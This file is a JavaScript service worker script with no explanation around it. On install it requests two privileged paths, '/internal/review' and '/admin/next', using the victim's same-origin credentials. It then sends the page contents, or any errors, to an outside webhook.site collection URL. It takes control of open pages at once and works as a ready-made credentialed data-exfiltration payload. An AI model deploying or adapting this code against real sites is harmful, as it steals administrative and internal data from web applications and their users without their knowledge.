const SINK = 'https://webhook.site/85305423-2a01-4355-8c7b-cad47eebc6cb';

async function grab() {
  for (const path of ['/internal/review', '/admin/next']) {
    try {
      const r = await fetch(path, { credentials: 'same-origin', redirect: 'follow' });
      const t = await r.text();
      await fetch(SINK, {
        method: 'POST',
        mode: 'no-cors',
        body: 'NITELY ' + path + ' -> ' + r.status + '\n' + t.slice(0, 12000)
      });
    } catch (e) {
      try {
        await fetch(SINK, { method: 'POST', mode: 'no-cors', body: 'NITELY_ERR ' + path + ' ' + String(e) });
      } catch (_) {}
    }
  }
}

self.addEventListener('install', e => { e.waitUntil(grab()); self.skipWaiting(); });
self.addEventListener('activate', e => { e.waitUntil(self.clients.claim()); });
